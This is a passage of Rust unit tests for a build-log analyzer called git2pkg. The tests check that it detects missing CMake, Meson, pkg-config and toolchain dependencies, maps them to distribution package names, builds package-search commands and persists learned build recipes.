        assert_eq!(
            staged_cmake_config_to_drop(line).as_deref(),
            Some("/work/deps-build/destdir/usr/local/lib/cmake/openssl")
        );
    }

    #[test]
    fn unusable_project_config_is_detected() {
        let text = r#"CMake Error at /work/deps-build/destdir/usr/local/lib/cmake/openssl/openssl-targets.cmake:84 (message):
  The imported target "OpenSSL::SSL" references the file
     "/work/deps-build/destdir/usr/local/lib/libssl.lib"
  but this file does not exist."#;
        assert_eq!(
            staged_cmake_config_to_drop(text).as_deref(),
            Some("/work/deps-build/destdir/usr/local/lib/cmake/openssl")
        );
        // System paths and other errors stay untouched.
        assert_eq!(
            staged_cmake_config_to_drop(
                "/usr/lib/cmake/Foo/Foo.cmake:1
but this file does not exist"
            ),
            None
        );
        assert_eq!(staged_cmake_config_to_drop("all good"), None);
        // The project source is not staging and is never removed.
        assert_eq!(
            staged_cmake_config_to_drop(
                "CMake Error at /work/src/cmake/modules/FindFoo.cmake:12 (message):\n  but this file does not exist"
            ),
            None
        );
        // Wrapped message (CMake wraps at 80 columns).
        let wrapped = "CMake Error at /work/build/lib/cmake/Thing/ThingConfig.cmake:4\n  The imported target references the file but this file does\n  not exist.";
        assert_eq!(
            staged_cmake_config_to_drop(wrapped).as_deref(),
            Some("/work/build/lib/cmake/Thing")
        );
    }

    #[test]
    fn pkg_config_names_from_project_messages() {
        let deps = analyze_output(
            "CMake Error at src/example/CMakeLists.txt:992 (message):\n  Neither webkit2gtk-4.1 nor webkit2gtk-4.0 was found.\n",
        );
        assert!(
            deps.contains(&MissingDep::PkgConfig("webkit2gtk-4.1".to_string())),
            "{deps:?}"
        );
        assert!(
            deps.contains(&MissingDep::PkgConfig("webkit2gtk-4.0".to_string())),
            "{deps:?}"
        );
    }

    #[test]
    fn detects_general_build_fixes() {
        let cstdint = "error: 'uint8_t' does not name a type";
        let fixes = detect_build_fixes(cstdint);
        assert!(fixes.iter().any(|fix| fix.key == "cstdint"));
        assert!(
            detect_build_fixes("source_group \"x\" is not a prefix of file \"y\"")
                .iter()
                .any(|fix| fix.key == "cmake_policy")
        );
        assert!(
            detect_build_fixes("third_party/foo.h: No such file or directory")
                .iter()
                .any(|fix| fix.key == "submodules")
        );
        assert!(detect_build_fixes("all good").is_empty());
    }

    #[test]
    fn detects_outdated_rustc_toolchain() {
        let unsupported = concat!(
            "error: rustc 1.85.1 is not supported by the following packages:\n",
            "  some_crate@1.2.3 requires rustc 1.89.0\n"
        );
        assert!(detect_outdated_rustc(unsupported));
        assert!(detect_build_fixes(unsupported)
            .iter()
            .any(|fix| fix.key == "rustup_toolchain"));

        let cannot_build = "error: some_crate cannot be built because it requires rustc 1.89.0";
        assert!(detect_outdated_rustc(cannot_build));

        let edition = concat!(
            "error: failed to parse manifest at `/work/src/Cargo.toml`\n",
            "Caused by:\n",
            "  feature `edition2024` is required\n",
            "  The package requires the Cargo feature called `edition2024`, but that\n",
            "  feature is not stabilized in this version of Cargo (1.75.0).\n"
        );
        assert!(detect_outdated_rustc(edition));
        assert!(is_toolchain_too_old(edition));
        assert_eq!(classify_failure(edition), FailureKind::Toolchain);
        assert!(detect_build_fixes(edition)
            .iter()
            .any(|fix| fix.key == "rustup_toolchain"));

        assert!(!detect_outdated_rustc(
            "error: could not compile some_crate"
        ));
        assert!(!detect_outdated_rustc("warning: rustc version is fine"));
    }

    #[test]
    fn mapping_store_learns_and_saves() {
        let nanos = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos();
        let path =
            std::env::temp_dir().join(format!("git2pkg-map-{}-{}.json", std::process::id(), nanos));
        let mut store = MappingStore::from_path(path.clone());
        assert!(path.exists(), "the file must be created automatically");
        assert_eq!(store.get("arch", "Boost").as_deref(), Some("boost"));
        store.learn("arch", "MyLib", "mylib-dev");
        assert_eq!(store.get("arch", "MyLib").as_deref(), Some("mylib-dev"));
        store.learn_negative("arch", "bogus-pkg");
        assert!(store.is_negative("arch", "bogus-pkg"));
        assert!(!store.is_negative("debian", "bogus-pkg"));
        assert!(store.learn_build_fix("cstdint", "-include cstdint"));
        assert_eq!(
            store.build_fix("cstdint").as_deref(),
            Some("-include cstdint")
        );
        assert!(store.learned_rule_count() >= 3);
        let json = fs::read_to_string(&path).unwrap();
        assert!(json.contains("packages"));
        assert!(json.contains("negative_cache"));
        assert!(json.contains("build_fixes"));
        let mut reloaded = MappingStore::from_path(path.clone());
        assert_eq!(reloaded.get("arch", "MyLib").as_deref(), Some("mylib-dev"));
        assert!(reloaded.is_negative("arch", "bogus-pkg"));
        assert_eq!(
            reloaded.build_fix("cstdint").as_deref(),
            Some("-include cstdint")
        );
        let _ = fs::remove_file(path);
    }

    #[test]
    fn cascade_builds_candidates_and_search_commands() {
        let dep = MissingDep::CMakeModule("PNG".into());
        assert_eq!(family_key(&DistroFamily::Arch), "arch");
        assert_eq!(family_key(&DistroFamily::Debian), "debian");
        assert_eq!(family_key(&DistroFamily::Fedora), "fedora");
        assert_eq!(family_key(&DistroFamily::Suse), "suse");

        let arch = candidate_names(&dep, "pacman");
        assert!(arch.contains(&"libpng".to_string()));

        let debian = candidate_names(&dep, "apt");
        assert!(debian.contains(&"libpng-dev".to_string()));
        assert!(debian.contains(&"png-dev".to_string()));

        let fedora = candidate_names(&dep, "dnf");
        assert!(fedora.contains(&"png-devel".to_string()));
        assert!(fedora.contains(&"libpng-devel".to_string()));

        let suse = candidate_names(&dep, "zypper");
        assert!(suse.contains(&"png-devel".to_string()));
        assert!(suse.contains(&"libpng-devel".to_string()));

        let header = MissingDep::Header("openssl/sha.h".into());
        assert!(probe_commands("pacman", &header)
            .iter()
            .any(|c| c == "pacman -Fx '/sha.h'"));
        assert!(probe_commands("apt", &header)
            .iter()
            .any(|c| c == "apt-file search '/sha.h'"));
        assert!(probe_commands("dnf", &header)
            .iter()
            .any(|c| c == "dnf provides '*/sha.h'"));
        assert!(probe_commands("zypper", &header)
            .iter()
            .any(|c| c == "zypper search --provides --match-exact 'sha.h'"));

        let commands = probe_commands("pacman", &dep);
        assert!(commands.iter().any(|c| c.contains("PNGConfig.cmake")));
        let pc = MissingDep::PkgConfig("ssl".into());
        assert!(probe_commands("dnf", &pc)
            .iter()
            .any(|c| c.contains("ssl.pc")));
    }

    #[test]
    fn cmake_policy_errors_are_detected() {
        assert!(is_cmake_policy_error(
            "CMake Error at libs/locale/CMakeLists.txt:231 (source_group): source_group \"x\" is not a prefix of file \"y\""
        ));
        assert!(is_cmake_policy_error(
            "Compatibility with CMake < 3.10 will be removed"
        ));
        assert!(!is_cmake_policy_error("Could NOT find PNG"));
    }

    #[test]
    fn configure_tool_errors_are_detected() {
        let out = "nasm/yasm not found or too old\nconfigure: error: yasm not found\nbash: nasm: command not found: nasm\n";
        let deps = analyze_output(out);
        assert!(deps.contains(&MissingDep::Tool("nasm".to_string())));
        assert!(deps.contains(&MissingDep::Tool("yasm".to_string())));
        assert!(!deps
            .iter()
            .any(|dep| matches!(dep, MissingDep::Tool(t) if is_generic_tool_word(t))));

        let shell = analyze_output("/work/build.sh: line 11: cargo: command not found");
        assert!(shell.contains(&MissingDep::Tool("cargo".to_string())));
        let tool = MissingDep::Tool("nasm".to_string());
        assert_eq!(tool.search_term(), "nasm");
        assert!(probe_commands("pacman", &tool).contains(&"pacman -F 'usr/bin/nasm'".to_string()));
        assert!(
            probe_commands("apt", &tool).contains(&"apt-file search 'usr/bin/nasm'".to_string())
        );
        assert!(probe_commands("dnf", &tool).contains(&"dnf provides '/usr/bin/nasm'".to_string()));
        assert!(probe_commands("zypper", &tool)
            .contains(&"zypper search --provides --match-exact '/usr/bin/nasm'".to_string()));
    }

    #[test]
    fn dso_error_names_the_missing_library() {
        let output = "libwx_gtk3u_core-3.1.a(utilsx11.cpp.o): undefined reference to symbol 'XGetWindowAttributes'\n/lib/x86_64-linux-gnu/libX11.so.6: error adding symbols: DSO missing from command line\n";
        assert_eq!(dso_missing_libraries(output), vec!["X11".to_string()]);
        assert!(last_build_error(output)
            .unwrap_or_default()
            .contains("DSO missing"));
    }

    #[test]
    fn positive_found_lines_are_not_parsed_as_errors() {
        let out = "-- Found EXPAT: /usr/lib/libexpat.so (found version \"2.10.0\")\n-- Found ZLIB: /usr/lib/libz.so (found version \"1.3.1\")\n";
        assert!(analyze_output(out).is_empty());
    }

    #[test]
    fn all_cmake_errors_of_a_run_are_captured() {
        let out = "CMake Error at cmake/deps.cmake:10 (find_package):\n  Could NOT find PNG (missing: PNG_LIBRARY)\n-- Could NOT find Eigen3 (missing: EIGEN3_INCLUDE_DIR)\nCould not find a package configuration file provided by \"Foo\" with any of\n";
        let deps = analyze_output(out);
        let modules: Vec<&str> = deps
            .iter()
            .filter_map(|dep| match dep {
                MissingDep::CMakeModule(m) => Some(m.as_str()),
                _ => None,
            })
            .collect();
        assert_eq!(modules, vec!["PNG", "Eigen3", "Foo"]);
    }

    #[test]
    fn invalid_package_names_are_rejected() {
        assert!(valid_package_name("libpng-dev"));
        assert!(valid_package_name("libjpeg-turbo"));
        assert!(!valid_package_name(""));
        assert!(!valid_package_name("-foundexpat"));
        assert!(!valid_package_name("--foundexpat:/usr/lib/libexpat.so"));
        assert!(!valid_package_name("foo bar"));
        assert!(!valid_package_name("foo(bar)"));
        assert!(!valid_package_name("extra/foo"));
        assert!(!valid_package_name("libfoo:amd64"));
    }

    #[test]
    fn duplicates_are_removed() {
        let out = "No package 'ssl' found\nNo package 'ssl' found\n";
        assert_eq!(analyze_output(out).len(), 1);
    }
    #[test]
    fn sha256_is_correct() {
        assert_eq!(
            sha256_hex("abc"),
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
        );
    }

    #[test]
    fn recipes_apply_only_to_their_distribution_family() {
        let path = temp_mapping_path("recipe-family");
        let mut store = MappingStore::from_path(path.clone());
        store.record_build_recipe(
            "example-app",
            BuildRecipe {
                signature: "cmake".to_string(),
                family: "arch".to_string(),
                strategy: "Default".to_string(),
                packages: vec!["fftw".to_string()],
                verified: true,
                ..BuildRecipe::default()
            },
        );
        assert!(store
            .apply_learned_recipe("example-app", "cmake", "arch", &[])
            .is_some());
        // Debian must not reuse Arch package names.
        assert!(store
            .apply_learned_recipe("example-app", "cmake", "debian", &[])
            .is_none());
        assert!(store
            .apply_learned_recipe("other-app", "cmake", "debian", &[])
            .is_none());
        let _ = fs::remove_file(path);
    }

    #[test]
    fn build_recipes_are_learned_and_found_again() {
        let dir = std::env::temp_dir().join(format!(
            "git2pkg-recipes-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap_or_default()
                .as_nanos()
        ));
        let path = dir.join("learned_mappings.json");
        let mut store = MappingStore::from_path(path.clone());
        let recipe = BuildRecipe {
            signature: "cmake+deps_dir+repo_script".to_string(),
            family: "arch".to_string(),
            strategy: "SystemLibsOnly".to_string(),
            skip_deps: true,
            packages: vec!["pkgconf".to_string()],
            ..Default::default()
        };
        store.record_build_recipe("example-app", recipe);

        let reloaded = MappingStore::from_path(path);
        let (exact, is_exact) = reloaded
            .apply_learned_recipe("example-app", "cmake+deps_dir+repo_script", "arch", &[])
            .unwrap();
        assert!(is_exact);
        assert!(exact.skip_deps);
        let (similar, by_signature) = reloaded
            .apply_learned_recipe("sample-tool", "cmake+deps_dir+repo_script", "arch", &[])
            .unwrap();
        assert!(!by_signature);
        assert_eq!(similar.strategy, "SystemLibsOnly");
        assert_eq!(reloaded.build_recipe_count(), 1);
        assert!(reloaded.learned_rule_count() >= 1);
        let _ = fs::remove_dir_all(dir);
    }

    #[test]
    fn repo_profiles_are_learned_and_skipped() {
        let dir = std::env::temp_dir().join(format!(
            "git2pkg-profiles-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap_or_default()
                .as_nanos()
        ));
        let path = dir.join("learned_mappings.json");
        let url = "example-app";

        let mut store = MappingStore::from_path(path.clone());
        assert!(!store.is_incomplete_strategy(url, "Default"));
        store.mark_incomplete_strategy(url, "Default");
        assert!(store.is_incomplete_strategy(url, "Default"));
        assert!(store.has_incomplete_default(url));
        assert_eq!(
            store.incomplete_strategies(url),
            vec!["Default".to_string()]
        );

        let reloaded = MappingStore::from_path(path);
        assert!(reloaded.is_incomplete_strategy(url, "Default"));
        assert!(reloaded.has_incomplete_default(url));
        assert_eq!(reloaded.learned_rule_count(), 1);
        assert_eq!(repo_profile_key(url), sha256_hex(&normalize_repo_url(url)));

        assert!(is_compiled_build_system("Cargo (Rust)"));
        assert!(!is_compiled_build_system("Unknown"));
        let _ = fs::remove_dir_all(dir);
    }

    #[test]
    fn distro_rejection_by_repo_scripts_is_detected() {
        assert!(detect_repo_script_distro_rejection(
            "Your distribution does not appear to be currently supported by these build scripts"
        ));
        assert!(detect_repo_script_distro_rejection(
            "unsupported distribution"
        ));
        assert!(detect_repo_script_distro_rejection(
            "Unsupported distro: example"
        ));
        assert!(detect_repo_script_distro_rejection(
            "not supported on this os"
        ));
        assert!(!detect_repo_script_distro_rejection(
            "error: could not compile"
        ));
    }

    #[test]
    fn learned_repo_packages_are_found_again_immediately() {
        let dir = std::env::temp_dir().join(format!(
            "git2pkg-repo-packages-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap_or_default()
                .as_nanos()
        ));
        let path = dir.join("learned_mappings.json");
        let mut store = MappingStore::from_path(path.clone());
        let packages = vec!["libpng".to_string(), "pkgconf".to_string()];
        store.record_build_recipe(
            "example-app",
            BuildRecipe {
                signature: "cmake".to_string(),
                family: "arch".to_string(),
                strategy: "Default".to_string(),
                ..BuildRecipe::default()
            },
        );
        store.record_repo_packages("example-app", "cmake", "arch", &packages);

        let reloaded = MappingStore::from_path(path);
        let (recipe, exact) = reloaded
            .apply_learned_recipe("example-app", "cmake", "arch", &[])
            .unwrap();
        assert!(exact);
        assert_eq!(recipe.signature, "cmake");
        assert_eq!(recipe.packages, packages);
        let _ = fs::remove_dir_all(dir);
    }

    #[test]
    fn cmake_findmodule_mappings_are_complete() {
        for module in [
            "Boost",
            "GLEW",
            "GLFW",
            "TBB",
            "OpenCV",
            "Eigen3",
            "CURL",
            "OpenSSL",
            "Freetype",
            "EXPAT",
            "ZLIB",
            "BZip2",
            "LibLZMA",
            "GTK2",
            "GTK3",
            "wxWidgets",
            "WebKit2GTK",
            "Cereal",
            "Qhull",
            "NLopt",
            "Assimp",
            "FFmpeg",
            "Curses",
        ] {
            for manager in ["pacman", "apt", "dnf", "zypper"] {
                assert!(
                    distro_package_name(module, manager).is_some(),
                    "{module} missing for {manager}"
                );
            }
        }
        assert_eq!(
            distro_package_name("Boost", "apt"),
            Some("libboost-all-dev")
        );
    }

    #[test]
    fn obsolete_incomplete_profiles_are_discarded() {
        let dir = std::env::temp_dir().join(format!(
            "g2p-obsolete-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap_or_default()
                .as_nanos()
        ));
        let _ = fs::create_dir_all(&dir);
        let path = dir.join("mappings.json");
        let json = r#"{"repo_profiles":{"repo:abc":["Standard","System-Bibliotheken ohne deps/-Vorbau","Direkter Build-System-Fallback"]}}"#;
        fs::write(&path, json).unwrap();
        // A file without a schema version is migrated: all failed-strategy
        // locks are dropped, so the GUI no longer claims every strategy failed.
        let mut store = MappingStore::from_path(path.clone());
        assert!(store.repo_profiles.is_empty(), "{:?}", store.repo_profiles);
        assert!(store.take_migration_note().is_some());

        // At the current schema only the obsolete labels are discarded.
        let current = format!(
            r#"{{"schema_version": {}, "repo_profiles": {{"repo:abc": ["Standard", "Default"]}}}}"#,
            RECIPE_SCHEMA_VERSION
        );
        fs::write(&path, current).unwrap();
        let store = MappingStore::from_path(path);
        assert_eq!(
            store.repo_profiles.get("repo:abc"),
            Some(&vec!["Default".to_string()])
        );
        let _ = fs::remove_dir_all(dir);
    }

    #[test]
    fn cmake_alternative_flags_are_extracted_from_error_message() {
        let output = "CMake Error at src/CMakeLists.txt:10 (find_package):\n  Some backend missing. Alternatively pass -DFOO_BAR=ON or pass -DENABLE_XYZ=OFF\nmirrors: set -DUSE_SYSTEM_FOO=ON\n";
        let flags = cmake_alternative_flags(output);
        assert_eq!(
            flags,
            vec![
                "-DFOO_BAR=ON".to_string(),
                "-DENABLE_XYZ=OFF".to_string(),
                "-DUSE_SYSTEM_FOO=ON".to_string(),
            ]
        );
        // The period at the end of a sentence is not part of the flag.
        assert_eq!(
            cmake_alternative_flags("Alternatively pass -DFOO=ON."),
            vec!["-DFOO=ON".to_string()]
        );
        assert!(cmake_alternative_flags("no hint here").is_empty());
    }

    #[test]
    fn cmake_status_with_using_bundled_is_no_missing_dependency() {
        let output = "-- IGL NOT found, using bundled version from third_party\n-- Optional plugin NOT found, using internal copy\n";
        assert!(analyze_output(output).is_empty());
        assert!(is_cmake_policy_error(
            "Compatibility with CMake < 3.5 has been removed."
        ));
        assert!(!is_cmake_policy_error("Could NOT find PNG"));
    }

    #[test]
    fn build_method_saved_only_after_verified_success() {
        let dir = std::env::temp_dir().join(format!(
            "g2p-verified-recipe-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap_or_default()
                .as_nanos()
        ));
        let path = dir.join("learned_mappings.json");
        let mut store = MappingStore::from_path(path.clone());
        let packages = vec!["boost".to_string()];
        store.record_repo_packages("example-app", "cmake-signature", "arch", &packages);

        // A program entry alone is not a verified recipe.
        let unverified = MappingStore::from_path(path.clone());
        assert!(unverified
            .apply_learned_recipe("example-app", "cmake-signature", "arch", &[])
            .is_none());

        store.record_build_recipe(
            "example-app",
            BuildRecipe {
                signature: "cmake-signature".to_string(),
                family: "arch".to_string(),
                strategy: "Default".to_string(),
                packages: packages.clone(),
                ..BuildRecipe::default()
            },
        );
        // A later package entry must not revoke the verification.
        store.record_repo_packages("example-app", "cmake-signature", "arch", &packages);
        let reloaded = MappingStore::from_path(path);
        let (recipe, exact) = reloaded
            .apply_learned_recipe("example-app", "cmake-signature", "arch", &[])
            .unwrap();
        assert!(exact);
        assert!(recipe.verified);
        assert_eq!(recipe.packages, packages);
        let _ = fs::remove_dir_all(dir);
    }

    #[test]
    fn cmake_option_flags_are_detected_generically() {
        let text = r#"
option(EXAMPLE_USE_SYSTEM_FOO "Use the system foo" OFF)
option(EXAMPLE_STATIC "Link foo statically" ON)
option(EXAMPLE_OTHER "Unrelated" OFF)
"#;
        let flags = cmake_option_flags_from_text(text, true, true);
        assert_eq!(
            flags,
            vec![
                "-DEXAMPLE_USE_SYSTEM_FOO=ON".to_string(),
                "-DEXAMPLE_STATIC=OFF".to_string(),
            ]
        );
        assert!(cmake_option_flags_from_text(text, false, false).is_empty());
    }

    #[test]
    fn pacman_file_database_package_name_is_parsed() {
        let commands = tool_file_database_commands("pacman", "example-tool");
        assert_eq!(commands[0], "pacman -Fy --noconfirm");
        assert_eq!(commands[1], "pacman -Fq '/usr/bin/example-tool'");
        let output = "usr/bin/example-tool is owned by extra/example-package 1.2.3-1\n";
        assert_eq!(
            packages_from_file_database(output, "example-tool"),
            vec!["example-package".to_string()]
        );
        assert!(tool_file_database_commands("pacman", "../bad").is_empty());
    }

    #[test]
    fn reset_removes_learning_file() {
        let dir = std::env::temp_dir().join(format!(
            "g2p-reset-learning-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap_or_default()
                .as_nanos()
        ));
        let path = dir.join("learned_mappings.json");
        fs::create_dir_all(&dir).unwrap();
        fs::write(&path, "{}").unwrap();
        assert_eq!(MappingStore::reset_at(&path), Ok(true));
        assert!(!path.exists());
        assert_eq!(MappingStore::reset_at(&path), Ok(false));
        let _ = fs::remove_dir_all(dir);
    }

    fn temp_mapping_path(name: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!(
            "g2p-{}-{}-{}",
            name,
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap_or_default()
                .as_nanos()
        ));
        fs::create_dir_all(&dir).unwrap();
        dir.join("learned_mappings.json")
    }

    #[test]
    fn pacman_file_database_parses_versions_with_colon() {
        let output = "extra/ffmpeg 2:9.1-1\n    usr/lib/pkgconfig/libavformat.pc\nextra/ffmpeg4.4 4.4.8-5\n    usr/lib/ffmpeg4.4/pkgconfig/libavformat.pc\n";
        let packages = packages_from_file_database(output, "libavformat");
        assert_eq!(
            packages,
            vec!["ffmpeg".to_string(), "ffmpeg4.4".to_string()]
        );

        let owned = "usr/bin/vdb_print is owned by devtools 1.0-1\n";
        assert_eq!(
            packages_from_file_database(owned, "vdb_print"),
            vec!["devtools".to_string()]
        );
    }

    #[test]
    fn apt_file_search_requires_the_exact_executable_name() {
        let output = "astrometry.net: /usr/bin/build-astrometry-index\nbuildd: /usr/bin/buildd\nbuild-essential: /usr/bin/build\n";
        assert_eq!(
            file_database_packages(output, "apt", "build"),
            vec!["build-essential".to_string()]
        );
    }

    #[test]
    fn file_database_hits_are_not_filtered_by_name() {
        // apt-file names `libgstreamer1.0-dev`, although the search term
        // `gstreamer-1.0` is spelled differently. The file hit is exact.
        let apt = "libgstreamer1.0-dev: /usr/lib/x86_64-linux-gnu/pkgconfig/gstreamer-1.0.pc\n";
        assert_eq!(
            file_database_packages(apt, "apt", "gstreamer-1.0"),
            vec!["libgstreamer1.0-dev".to_string()]
        );

        let dnf = "libgstreamer1.0-devel-1.26.2-1.fc45.x86_64 : Development files\n";
        assert_eq!(
            file_database_packages(dnf, "dnf", "gstreamer-1.0"),
            vec!["libgstreamer1.0-devel".to_string()]
        );
    }

    #[test]
    fn no_duplicate_lib_package_names() {
        let names = candidate_names(&MissingDep::PkgConfig("libavformat".to_string()), "pacman");
        assert!(
            !names.iter().any(|name| name == "liblibavformat"),
            "{names:?}"
        );
        assert!(names.iter().any(|name| name == "libavformat"), "{names:?}");

        let plain = candidate_names(&MissingDep::PkgConfig("zlib".to_string()), "pacman");
        assert!(plain.iter().any(|name| name == "libzlib"), "{plain:?}");
    }

    #[test]
    fn too_old_cpp_compiler_is_detected() {
        let output = "CMake Error at CMakeLists.txt:127 (message):\n  The compiler doesn't support std::ranges::to\n";
        assert!(is_compiler_too_old(output));
        assert_eq!(classify_failure(output), FailureKind::SourceCode);
        assert!(detect_build_fixes(output)
            .iter()
            .any(|fix| fix.key == "newer_gxx"));

        let probe = "-- Looking for __cpp_lib_ranges_to_container - not found\n";
        assert!(is_compiler_too_old(probe));

        assert!(!is_compiler_too_old("undefined reference to `x'"));
    }

    #[test]
    fn neither_nor_message_becomes_a_dependency() {
        let deps = analyze_output(
            "CMake Warning at cmake/modules/FindOpenVDB.cmake:349 (message):\n\
             \tNeither Imath (OpenEXR v3) nor IlmBase (OpenEXR v2) can be found!",
        );
        assert!(
            deps.iter()
                .any(|dep| matches!(dep, MissingDep::CMakeModule(name) if name == "Imath")),
            "{deps:?}"
        );
    }

    #[test]
    fn cmake_own_modules_are_ignored() {
        let output = "CMake Error at /usr/share/cmake/Modules/FindPackageHandleStandardArgs.cmake:290 (message):\n  Could NOT find Boost (missing: Boost_INCLUDE_DIR) (Required is at least version \"1.83.0\")\n";
        let deps = analyze_output(output);
        assert!(
            !deps
                .iter()
                .any(|dep| matches!(dep, MissingDep::CMakeModule(name) if name == "PackageHandleStandardArgs")),
            "{deps:?}"
        );
        assert!(
            deps.iter()
                .any(|dep| matches!(dep, MissingDep::CMakeModule(name) if name == "Boost")),
            "{deps:?}"
        );
    }

    #[test]
    fn bundled_find_module_is_no_abi_conflict() {
        let output = "-- Could NOT find OpenVDB (missing: OpenVDB_INCLUDE_DIR OpenVDB_LIB_COMPONENTS openvdb) (Required is at least version \"5.0\")\n\
                      CMake Warning at cmake/modules/FindOpenVDB.cmake:328 (message):\n\
                        Unable to determine OpenVDB ABI version from OpenVDB installation.\n\
                      CMake Error at CMakeLists.txt:699 (message):\n\
                        OpenVDB could not be found with the bundled find module.";
        assert_eq!(detect_abi_mismatch(output), None);
        assert_eq!(classify_failure(output), FailureKind::Dependency);
        let deps = analyze_output(output);
        assert!(
            deps.iter()
                .any(|dep| matches!(dep, MissingDep::CMakeModule(name) if name == "OpenVDB")),
            "{deps:?}"
        );
        // Real conflicts stay conflicts.
        assert!(detect_abi_mismatch("error: incompatible ABI detected").is_some());
    }

    #[test]
    fn cmake_module_also_searches_the_library_file() {
        let probes = probe_commands("pacman", &MissingDep::CMakeModule("OpenVDB".to_string()));
        assert!(
            probes.iter().any(|cmd| cmd.contains("libopenvdb.so")),
            "{probes:?}"
        );
    }

    #[test]
    fn old_cargo_is_detected_from_lockfile() {
        let output = "error: failed to parse lock file at: /work/src/Cargo.lock\n\
                      Caused by:\n  lock file version 4 requires `-Znext-lockfile-bump`";
        assert!(detect_outdated_rustc(output));
        assert!(is_toolchain_too_old(output));
        assert_eq!(classify_failure(output), FailureKind::Toolchain);
        assert!(detect_build_fixes(output)
            .iter()
            .any(|fix| fix.key == "rustup_toolchain"));
    }

    #[test]
    fn detects_meson_dependencies() {
        let deps = analyze_output(
            "Run-time dependency libavformat found: NO  (tried pkg-config and cmake)\n\
             app/meson.build:146:4: ERROR: Dependency \"libavformat\" not found (tried pkg-config and cmake)",
        );
        assert!(
            deps.iter()
                .any(|dep| matches!(dep, MissingDep::PkgConfig(name) if name == "libavformat")),
            "{deps:?}"
        );

        // A successful Meson configure lists optional dependencies as
        // "found: NO". They are already disabled and must not be installed.
        let optional = analyze_output(
            "Run-time dependency libinotify found: NO (tried pkgconfig and cmake)\n\
             Run-time dependency epoll-shim found: NO (tried pkgconfig and cmake)\n\
             Build targets in project: 42\n",
        );
        assert!(
            !optional.iter().any(|dep| matches!(
                dep,
                MissingDep::PkgConfig(name) if name == "libinotify" || name == "epoll-shim"
            )),
            "{optional:?}"
        );

        // A required dependency that exists only as a downloadable fallback
        // reports the wrap error; the preceding line names the package.
        let wrapped = analyze_output(
            "Run-time dependency fmt found: NO (tried pkgconfig and cmake)\n\
             Looking for a fallback subproject for the dependency fmt\n\
             ERROR: Subproject fmt is buildable: NO\n\
             ERROR: Automatic wrap-based subproject downloading is disabled\n",
        );
        assert!(
            wrapped
                .iter()
                .any(|dep| matches!(dep, MissingDep::PkgConfig(name) if name == "fmt")),
            "{wrapped:?}"
        );
        // An optional fallback is disabled without the fatal wrap error.
        let optional_wrap = analyze_output(
            "Looking for a fallback subproject for the dependency libsample-feature\n\
             Automatic wrap-based subproject downloading is disabled\n\
             Subproject libsample-feature is buildable: NO (disabling)\n\
             Message: sample-feature is not found. Building sample-tool without sample-feature\n",
        );
        assert!(
            !optional_wrap.iter().any(
                |dep| matches!(dep, MissingDep::PkgConfig(name) if name == "libsample-feature")
            ),
            "{optional_wrap:?}"
        );

        let tools = analyze_output("Program 'nasm' found: NO");
        assert!(
            tools
                .iter()
                .any(|dep| matches!(dep, MissingDep::Tool(name) if name == "nasm")),
            "{tools:?}"
        );
    }

    #[test]
    fn classifies_package_markers_and_msrv() {
        assert_eq!(
            classify_failure("__GIT2PKG_EMPTY_PACKAGE__"),
            FailureKind::EmptyPackage
        );
        assert_eq!(
            classify_failure("__GIT2PKG_NO_ARTIFACT__"),
            FailureKind::NoArtifact
        );
        assert_eq!(
            classify_failure("error: rustc 1.85.1 is not supported by the following packages:"),
            FailureKind::Toolchain
        );
        assert_eq!(
            classify_failure("package `foo` requires rustc 1.97.0"),
            FailureKind::Toolchain
        );
        // Text patterns must not override the markers.
        assert_eq!(
            classify_failure("__GIT2PKG_EMPTY_PACKAGE__\nCMake Error: Could NOT find ZLIB"),
            FailureKind::EmptyPackage
        );
        assert_eq!(
            FailureKind::EmptyPackage.label(),
            "package contains no binaries"
        );
        assert!(FailureKind::Toolchain.hint().contains("toolchain"));
        assert!(FailureKind::EmptyPackage.hint().contains("install prefix"));
    }

    #[test]
    fn classifies_errors_correctly() {
        assert_eq!(
            classify_failure("CMake Error: Could NOT find ZLIB"),
            FailureKind::Dependency
        );
        assert_eq!(
            classify_failure("dpkg-deb: error: parsing file '/x' near line 6"),
            FailureKind::Packaging
        );
        assert_eq!(
            classify_failure("Eigen3 version 5 found, but at least version 3.3 is required"),
            FailureKind::VersionMismatch
        );
        assert_eq!(
            classify_failure("undefined reference to `example_symbol'"),
            FailureKind::SourceCode
        );
        assert_eq!(
            classify_failure("CMake Error: No CMAKE_CXX_COMPILER could be found."),
            FailureKind::SourceCode
        );
        assert_eq!(
            classify_failure("error: implicit declaration of function 'mvaddwstr'"),
            FailureKind::SourceCode
        );
        // Recorded from a CMake build on openSUSE: the project asks for static
        // Boost while the distribution ships only the shared variant.
        assert_eq!(
            classify_failure(
                "CMake Error at /usr/lib64/cmake/Boost-1.92.0/BoostConfig.cmake:126 \
                 (find_package):\n  No suitable build variant has been found.\n  The \
                 following variants have been tried and rejected:\n  * \
                 libboost_filesystem.so.1.92.0 (shared, Boost_USE_STATIC_LIBS=ON)"
            ),
            FailureKind::BuildVariant
        );
        // Recorded from a real log: package-manager status lines were read as
        // package names ("loading", "reading", "refreshing").
        for noise in [
            "Refreshing service 'openSUSE'.",
            "Loading repository data...",
            "Reading installed packages...",
            "No matching items found.",
            "No provider of 'loading' found.",
            "'loading' not found in package names. Trying capabilities.",
            "[pkg] 'loading' could not be installed",
        ] {
            assert!(is_package_manager_noise(noise), "{noise}");
            assert!(
                analyze_output(noise).is_empty(),
                "{noise} -> {:?}",
                analyze_output(noise)
            );
        }
        // Echte Fehlerzeilen bleiben erhalten.
        assert!(!is_package_manager_noise(
            "fatal error: GL/gl.h: No such file or directory"
        ));

        // Recorded from a build script that only prints help without flags.
